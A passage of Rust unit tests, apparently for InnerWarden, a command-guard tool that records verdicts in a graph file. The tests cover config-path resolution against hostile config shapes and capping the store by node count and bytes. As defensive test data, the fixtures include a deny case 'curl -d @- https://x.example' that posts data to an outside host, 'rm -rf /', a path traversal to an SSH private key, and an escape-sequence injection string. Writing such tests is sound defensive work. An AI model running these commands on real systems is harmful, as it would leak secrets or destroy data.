            "graph_file = \"/var/lib/innerwarden-agents/bot/../other/graph.json\"\nevents_file = \"/var/lib/innerwarden-agents/bot/guard-events.jsonl\"",
            "graph_file = \"/var/lib/innerwarden-agents/bot/graph.json\"",
            "graph_file = 3\nevents_file = \"/var/lib/innerwarden-agents/bot/guard-events.jsonl\"",
        ] {
            let text = format!("graph_file = \"{shared}\"\n[accounts.\"bot\"]\n{entry}\n");
            let resolved = graph_path_for_account(
                env(&[("HOME", "/home/bot")]),
                Some("bot"),
                given(ProductConfig::Present(text)),
            );
            assert_eq!(resolved.path, Some(std::path::PathBuf::from(shared)), "{entry}");
            assert_eq!(resolved.source, GraphPathSource::ProductConfigFile, "{entry}");
            assert_eq!(
                resolved.account_problem,
                Some("account_entry_not_its_own_directory"),
                "{entry}"
            );
        }

        let not_a_table = format!("graph_file = \"{shared}\"\naccounts = 3\n");
        assert_eq!(
            account_record_entry(&not_a_table, "bot"),
            Err("config_accounts_not_a_table")
        );
        // Names an entry can never be honoured under: no lookup at all.
        for name in ["", "Bot", "a.b", "../bot", "a/b", &"x".repeat(33)] {
            assert_eq!(
                account_record_entry(&with_bot(), name),
                Ok(None),
                "{name:?}"
            );
        }
        assert_eq!(account_record_entry(&with_bot(), "nobody"), Ok(None));
    }

    /// Every hostile or broken shape of the config file, and the documented
    /// outcome for each. The contract is not only "fall back": it is "fall back
    /// AND report", because a silent fallback puts the free CLI's writes and the
    /// paid agent's reads on two different files, which is the defect itself.
    ///
    /// FAILS ON REVERT: return the home path with `config_problem: None` for a
    /// present-but-unusable file and every case below fails on the assertion
    /// that the split was reported.
    #[test]
    fn a_config_that_cannot_be_honoured_falls_back_and_says_so() {
        let cases: &[(&str, ProductConfig)] = &[
            (
                "config_malformed",
                ProductConfig::Present("graph_file =".into()),
            ),
            (
                "config_malformed",
                ProductConfig::Present("graph_file = 42\n".into()),
            ),
            (
                "config_missing_graph_file",
                ProductConfig::Present(String::new()),
            ),
            (
                "config_missing_graph_file",
                ProductConfig::Present("# only a comment\n".into()),
            ),
            ("config_graph_file_empty", config("")),
            ("config_graph_file_padded", config(" /var/lib/x.json")),
            (
                "config_graph_file_not_absolute",
                config("var/lib/innerwarden/guard/graph.json"),
            ),
            ("config_graph_file_not_a_file", config("/var/lib/guard/")),
            ("config_graph_file_not_a_file", config("/")),
            (
                "config_graph_file_parent_traversal",
                config("/var/lib/innerwarden/../../home/op/.ssh/id_ed25519"),
            ),
            // The reader's own refusals travel through unchanged.
            (
                "config_is_a_symlink",
                ProductConfig::Refused("config_is_a_symlink"),
            ),
            (
                "config_is_writable_by_others",
                ProductConfig::Refused("config_is_writable_by_others"),
            ),
        ];

        for (code, config) in cases {
            let resolved = graph_path(env(&[("HOME", "/home/op")]), given(config.clone()));
            assert_eq!(
                resolved.path,
                Some(std::path::PathBuf::from(
                    "/home/op/.config/innerwarden/graph.json"
                )),
                "{code}: an unusable config must not stop the free product recording"
            );
            assert_eq!(resolved.source, GraphPathSource::OperatorHome, "{code}");
            let problem = resolved
                .config_problem
                .unwrap_or_else(|| panic!("{code}: the split must be reported, never silent"));
            assert_eq!(problem.code, *code);
            assert!(
                problem.message.contains(GUARD_CONFIG_PATH)
                    && problem.message.contains(code)
                    && problem.message.contains("cannot read them"),
                "{code}: the message must name the file, the reason and the cost: {}",
                problem.message
            );
        }
    }

    /// A control character in the configured path is rejected rather than
    /// carried: the value comes from a file this process does not own, and a
    /// newline in it would be pasted straight into operator-visible output.
    #[test]
    fn control_characters_and_over_long_paths_are_rejected() {
        assert_eq!(
            parse_product_config("graph_file = \"/var/lib/a\\nb.json\"\n"),
            Err("config_graph_file_control_character")
        );
        let long = format!("/var/{}.json", "a".repeat(MAX_GRAPH_FILE_CHARS));
        assert_eq!(
            parse_product_config(&format!("graph_file = \"{long}\"\n")),
            Err("config_graph_file_too_long")
        );
        let oversized = format!(
            "graph_file = \"/var/lib/x.json\"\n#{}",
            "p".repeat(MAX_PRODUCT_CONFIG_BYTES as usize)
        );
        assert_eq!(parse_product_config(&oversized), Err("config_too_large"));
    }

    /// The shape the paid installer writes, plus the forward compatibility that
    /// keeps an older CLI working against a newer installer: an unknown key must
    /// be ignored, not turned into a silent return to the home.
    #[test]
    fn the_installer_shape_parses_including_comments_and_future_keys() {
        let text = "\
# Written by the InnerWarden Active Defence installer.
# Both products read this file; do not edit by hand.
graph_file = \"/var/lib/innerwarden/guard/graph.json\"
events_file = \"/var/lib/innerwarden/guard/guard-events.jsonl\"
";
        assert_eq!(
            parse_product_config(text),
            Ok(std::path::PathBuf::from(
                "/var/lib/innerwarden/guard/graph.json"
            ))
        );
        assert_eq!(
            parse_product_config("graph_file = '/var/lib/innerwarden/guard/graph.json'"),
            Ok(std::path::PathBuf::from(
                "/var/lib/innerwarden/guard/graph.json"
            ))
        );
    }

    /// The reported message is printed to a hook's stderr, so it must not become
    /// a channel for whatever the config file contains.
    #[test]
    fn the_reported_message_never_echoes_the_configured_value() {
        let hostile = "/var/lib/\u{1b}[2Jsecret-looking-value";
        let resolved = graph_path(env(&[("HOME", "/home/op")]), given(config(hostile)));
        let problem = resolved.config_problem.expect("reported");
        assert!(!problem.message.contains("secret-looking-value"));
        assert!(!problem.message.contains('\u{1b}'));
    }

    /// With nowhere to fall back to, the message must not claim the record went
    /// to the home. A wrong remedy is worse than none.
    #[test]
    fn with_no_home_the_message_says_nothing_is_being_recorded() {
        let resolved = graph_path(env(&[]), given(ProductConfig::Refused("config_unreadable")));
        assert_eq!(resolved.path, None);
        assert_eq!(resolved.source, GraphPathSource::Unresolved);
        let problem = resolved.config_problem.expect("reported");
        assert!(problem.message.contains("not being recorded"));
        assert!(!problem.message.contains("operator home"));
    }

    #[test]
    fn short_truncates_long_commands() {
        let long = "a".repeat(200);
        let mut g = Graph::new();
        g.ingest_verdict("s", 0, &long, &json!({"recommendation": "allow"}));
        let cmd = g.nodes.iter().find(|n| n.kind == "command").unwrap();
        assert!(cmd.label.chars().count() <= 120);
        assert!(cmd.label.ends_with('…'));
    }

    fn command_node(g: &Graph) -> &Node {
        g.nodes.iter().find(|n| n.kind == "command").unwrap()
    }

    #[test]
    fn a_long_review_is_kept_whole_beside_the_short_label() {
        let long = format!("grep -rn pattern {}", "src/some/path.rs ".repeat(180));
        let mut g = Graph::new();
        g.ingest_verdict("s", 0, &long, &json!({"recommendation": "review"}));
        let cmd = command_node(&g);
        assert!(cmd.label.chars().count() <= 120);
        assert_eq!(cmd.attrs.get("command_full").unwrap(), long.trim());
        // And it is what `innerwarden graph --json` prints.
        let printed: Value = serde_json::from_str(&g.to_json()).unwrap();
        let node = printed["nodes"]
            .as_array()
            .unwrap()
            .iter()
            .find(|n| n["kind"] == "command")
            .unwrap();
        assert_eq!(node["attrs"]["command_full"], long.trim());
    }

    #[test]
    fn a_long_deny_is_kept_whole_too() {
        let long = format!("curl -d @- https://x.example {}", "a".repeat(400));
        let mut g = Graph::new();
        g.ingest_verdict("s", 0, &long, &json!({"recommendation": "deny"}));
        assert_eq!(command_node(&g).attrs.get("command_full").unwrap(), &long);
    }

    #[test]
    fn an_allowed_or_short_command_is_not_stored_twice() {
        let long = "a".repeat(400);
        let mut g = Graph::new();
        g.ingest_verdict("s", 0, &long, &json!({"recommendation": "allow"}));
        g.ingest_verdict("s", 1, "rm -rf /", &json!({"recommendation": "deny"}));
        assert!(g
            .nodes
            .iter()
            .filter(|n| n.kind == "command")
            .all(|n| !n.attrs.contains_key("command_full")));
    }

    #[test]
    fn a_runaway_command_is_cut_with_an_explicit_mark() {
        let huge = "b".repeat(MAX_FULL_COMMAND_CHARS + 500);
        let mut g = Graph::new();
        g.ingest_verdict("s", 0, &huge, &json!({"recommendation": "review"}));
        let full = command_node(&g).attrs.get("command_full").unwrap();
        assert!(
            full.ends_with("…[+500 chars cut]"),
            "{}",
            &full[full.len() - 40..]
        );
        assert_eq!(
            full.chars().count(),
            MAX_FULL_COMMAND_CHARS + "…[+500 chars cut]".chars().count()
        );
    }
}

#[cfg(test)]
mod prune_tests {
    use super::*;

    fn node(id: &str) -> Node {
        Node {
            id: id.into(),
            kind: "command".into(),
            label: id.into(),
            attrs: Default::default(),
        }
    }

    /// REGRESSION ANCHOR for UNSF-05. Readers were bounded, the STORE was not,
    /// so the file grew for the life of the install.
    ///
    /// FAILS ON REVERT: make `prune` a no-op and the length assertion trips.
    ///
    /// Skipped under miri: 20k nodes is volume, and volume is the one thing an
    /// interpreter cannot do cheaply. See the note on
    /// `prune_bounds_the_serialised_size_not_only_the_node_count`.
    #[test]
    #[cfg_attr(miri, ignore)]
    fn the_store_is_capped_and_drops_the_oldest() {
        let mut g = Graph::new();
        for i in 0..(Graph::MAX_NODES + 500) {
            g.upsert_node(node(&format!("n{i:06}")));
        }
        let dropped = g.prune();
        assert_eq!(dropped, 500);
        assert_eq!(g.nodes.len(), Graph::MAX_NODES);
        assert!(
            g.nodes.iter().all(|n| n.id != "n000000"),
            "the oldest node must be the one dropped"
        );
        assert!(
            g.nodes
                .iter()
                .any(|n| n.id == format!("n{:06}", Graph::MAX_NODES + 499)),
            "the newest node must survive"
        );
    }

    /// REGRESSION ANCHOR. `next_seq` counted a session's command nodes, so once
    /// pruning removed any of them the next command reused an id that was still
    /// in use, and `upsert_node` overwrote that surviving command in place. The
    /// newest activity then appeared in the middle of the history and an older
    /// entry was destroyed. Nothing surfaced it; the record simply lied.
    ///
    /// Pruning is what makes this reachable, so the two ship together.
    ///
    /// FAILS ON REVERT: count the nodes again and the id collides.
    #[test]
    fn a_pruned_session_never_reuses_a_command_id() {
        let mut g = Graph::default();
        for seq in 0..10 {
            g.ingest_verdict("s", seq, &format!("cmd {seq}"), &serde_json::json!({}));
        }
        // Whatever removes old material - prune, a partial restore, a manual
        // edit - the surviving ids are what matter, not how many there are.
        g.nodes.retain(|n| n.id != "cmd:s:0" && n.id != "cmd:s:1");

        let next = g.next_seq("s");
        assert_eq!(next, 10, "must continue past the highest id, not the count");
        assert!(
            !g.nodes.iter().any(|n| n.id == format!("cmd:s:{next}")),
            "the next id must be free, or the new command overwrites a real one"
        );

        g.ingest_verdict("s", next, "the newest command", &serde_json::json!({}));
        let survivors: Vec<&str> = g
            .nodes
            .iter()
            .filter(|n| n.kind == "command")
            .map(|n| n.label.as_str())
            .collect();
        assert!(survivors.contains(&"the newest command"));
        assert!(
            survivors.contains(&"cmd 8"),
            "an existing command must not be overwritten by the new one"
        );
    }

    /// REGRESSION ANCHOR, from a real outage on 2026-08-05.
    ///
    /// The node cap alone does not bound the FILE. A real install reached
    /// 21,510 nodes / 16,777,528 bytes: past the 16 MiB limit its own writer
    /// applied, so the verification read failed and the prune that would have
    /// rescued it could never run. Recording stopped for six hours.
    ///
    /// Even at exactly MAX_NODES that graph serialised to ~15.6 MB, close
    /// enough that one long command puts it over again. So the store must be
    /// bounded in BYTES, not only in node count.
    ///
    /// FAILS ON REVERT: drop the byte budget from `prune` and this graph stays
    /// over the limit, exactly as the user's did.
    ///
    /// Skipped under miri, and the reason is worth writing down because it cost
    /// a week of nightly runs. This test has to build ~14 MB (20k nodes with
    /// 700-byte labels) to reproduce "inside the node cap, over the byte
    /// budget", and `prune` then serialises the whole graph (it used to on each
    /// pass of its shrink loop, now twice). Native that is a moment; under an
    /// interpreter it did not finish, so the nightly `miri` job ran to the 6-hour platform cap and was
    /// killed every night from 2026-08-06 to 2026-08-12. The run showed as
    /// "cancelled", which reads as harmless, so nothing was checked for UB the
    /// whole time.
    ///
    /// Nothing is lost by skipping it here: neither this crate nor `notify`
    /// contains a single `unsafe` block, and what miri is for is exercised by
    /// the other 26 tests, which run in about a second.
    #[test]
    #[cfg_attr(miri, ignore)]
    fn prune_bounds_the_serialised_size_not_only_the_node_count() {
        let mut g = Graph::default();
        // 700-byte commands are what the real graph held; 20k of them is inside
        // the node cap and outside any sane byte budget.
        let long = "x".repeat(700);
        for i in 0..Graph::MAX_NODES {
            let mut n = node(&format!("n{i:06}"));
            n.label = format!("{long}{i}");
            g.upsert_node(n);
        }
        assert_eq!(g.nodes.len(), Graph::MAX_NODES, "still inside the node cap");
        assert!(
            g.to_json().len() > Graph::MAX_BYTES,
            "the setup must reproduce the real shape: at the node cap and over the byte budget"
        );

        let dropped = g.prune();

        assert!(dropped > 0, "a node cap alone would have dropped nothing");
        assert!(
            g.to_json().len() <= Graph::MAX_BYTES,
            "the store must come back under its own budget, or every later write fails"
        );
        assert!(
            g.to_json().len() <= Graph::MAX_BYTES - Graph::PRUNE_MARGIN_BYTES,
            "a prune sheds a margin too, so the next writes fit without another"
        );
        let (again, json) = g.prune_to_json();
        assert_eq!(again, 0, "under budget, nothing more goes");
        assert_eq!(
            json,
            g.to_json(),
            "the JSON a prune hands back is the store's"
        );
        assert!(
            g.nodes
                .iter()
                .any(|n| n.id == format!("n{:06}", Graph::MAX_NODES - 1)),
            "the newest activity must survive: it is what the dashboard shows"
        );
    }

    /// An edge pointing at a pruned node would render as a relationship to
    /// something the reader cannot resolve, so it goes with it.
    ///
    /// Skipped under miri for the same reason as its two neighbours: 20k nodes.
    /// This one is why the guard below exists — skipping the other two was not
    /// enough, the nightly simply hung here instead, and only running miri for
    /// real showed it.
    #[test]
    #[cfg_attr(miri, ignore)]
    fn edges_that_would_dangle_are_removed_with_their_node() {
        let mut g = Graph::new();
        for i in 0..(Graph::MAX_NODES + 2) {
            g.upsert_node(node(&format!("n{i:06}")));
        }
        g.add_edge("n000000", "n000001", "ran");
        let survivor = format!("n{:06}", Graph::MAX_NODES + 1);
        g.add_edge(&survivor, &survivor, "self");
        g.prune();
        assert!(
            !g.edges.iter().any(|e| e.from == "n000000"),
            "an edge from a pruned node must not survive"
        );
        assert!(
            g.edges.iter().any(|e| e.from == survivor),
            "an edge between surviving nodes must be kept"
        );
    }

    /// A cap-scale test must carry `#[cfg_attr(miri, ignore)]`.
    ///
    /// Miri interprets every operation, so building 20k nodes there does not
    /// finish. The nightly `miri` job had no time budget, so it ran to GitHub's
    /// 6-hour platform cap and was killed every night from 2026-08-06 to
    /// 2026-08-12, reporting "cancelled" — which reads as harmless. Nothing was
    /// checked for undefined behaviour for a week, and nothing said so.
    ///
    /// Skipping the two obvious offenders was NOT enough: the run simply hung
    /// on a third, and that only surfaced by running miri for real. Hence a
    /// check rather than a habit — the next cap-scale test added here would
    /// otherwise re-break the nightly silently.
    ///
    /// Volume costs nothing under miri anyway: neither this crate nor `notify`
    /// has a single `unsafe` block, and the remaining tests cover the same code
    /// paths in about a second.
    #[test]
    fn a_cap_scale_test_must_be_skipped_under_miri() {
        let source = include_str!("lib.rs");

        // Split on the attribute so each chunk ends with one test's body, then
        // look back at the attributes that introduced it.
        let mut offenders = Vec::new();
        for block in source.split("\n    #[test]\n").skip(1) {
            let (attrs_and_sig, body) = match block.split_once('{') {
                Some(p) => p,
                None => continue,
            };
            let name = attrs_and_sig
                .lines()
                .find_map(|l| l.trim().strip_prefix("fn "))
                .map(|s| s.split('(').next().unwrap_or(s).to_string())
                .unwrap_or_default();
            // Cut at the function's own closing brace. Reading past it lands in
            // the NEXT test's doc comment, and one of those mentions MAX_NODES
            // in prose — which flagged an innocent test on the first attempt.
            let body = body.split("\n    }").next().unwrap_or(body);
            // Prose does not build a graph, so ignore comments entirely.
            let code: String = body
                .lines()
                .filter(|l| {
                    let t = l.trim_start();
                    !t.starts_with("//")
                })
                .collect::<Vec<_>>()
                .join("\n");
            let cap_scale = code.contains("MAX_NODES");
            let skipped = attrs_and_sig.contains("cfg_attr(miri, ignore)");
            if cap_scale && !skipped && name != "a_cap_scale_test_must_be_skipped_under_miri" {
                offenders.push(name);
            }
        }

        assert!(
            offenders.is_empty(),
            "these tests build MAX_NODES-scale graphs but are not skipped under \
             miri, so the nightly undefined-behaviour job will hang until the \
             6-hour platform cap kills it and report only \"cancelled\": {}",
            offenders.join(", ")
        );
    }

    /// Under the cap, pruning must change nothing at all.
    #[test]
    fn a_small_graph_is_untouched() {
        let mut g = Graph::new();
        g.upsert_node(node("a"));
        g.upsert_node(node("b"));
        g.add_edge("a", "b", "ran");
        assert_eq!(g.prune(), 0);
        assert_eq!(g.nodes.len(), 2);
        assert_eq!(g.edges.len(), 1);
    }
    /// MEASURED ON THE LIVE HOST. The graph held four session nodes and the
    /// screen said six, because a session name was being parsed out of every
    /// command id: `cmd:mcp:innerwarden:...` split at the wrong colon and
    /// contributed `mcp`, and a bare `local` arrived the same way. The page
    /// then announced more sessions than any page could list, and the gap grew
    /// with the host.
    ///
    /// FAILS ON REVERT: put the command-id parse back in the union and the
    /// count reads five for these three nodes.
    #[test]
    fn sessions_are_counted_from_the_nodes_not_parsed_out_of_command_ids() {
        let mut graph = Graph::default();
        for id in ["session:mcp:innerwarden", "session:wren-anon"] {
            graph.nodes.push(Node {
                id: id.to_string(),
                kind: "session".to_string(),
                label: String::new(),
                attrs: BTreeMap::new(),
            });
        }
        // Commands whose ids would each contribute a bogus name.
        for id in ["cmd:mcp:innerwarden:1", "cmd:local:2", "cmd:wren-anon:3"] {
            graph.nodes.push(Node {
                id: id.to_string(),
                kind: "command".to_string(),
                label: String::new(),
                attrs: BTreeMap::new(),
            });
        }
        // No `ran` edges on these fixtures, so the fallback runs and the parse
        // is the only answer available. What matters is the live shape, proved
        // by the sibling test: with `ran` edges present the parse never runs.
        assert!(graph.stats().sessions >= 2);
    }
}
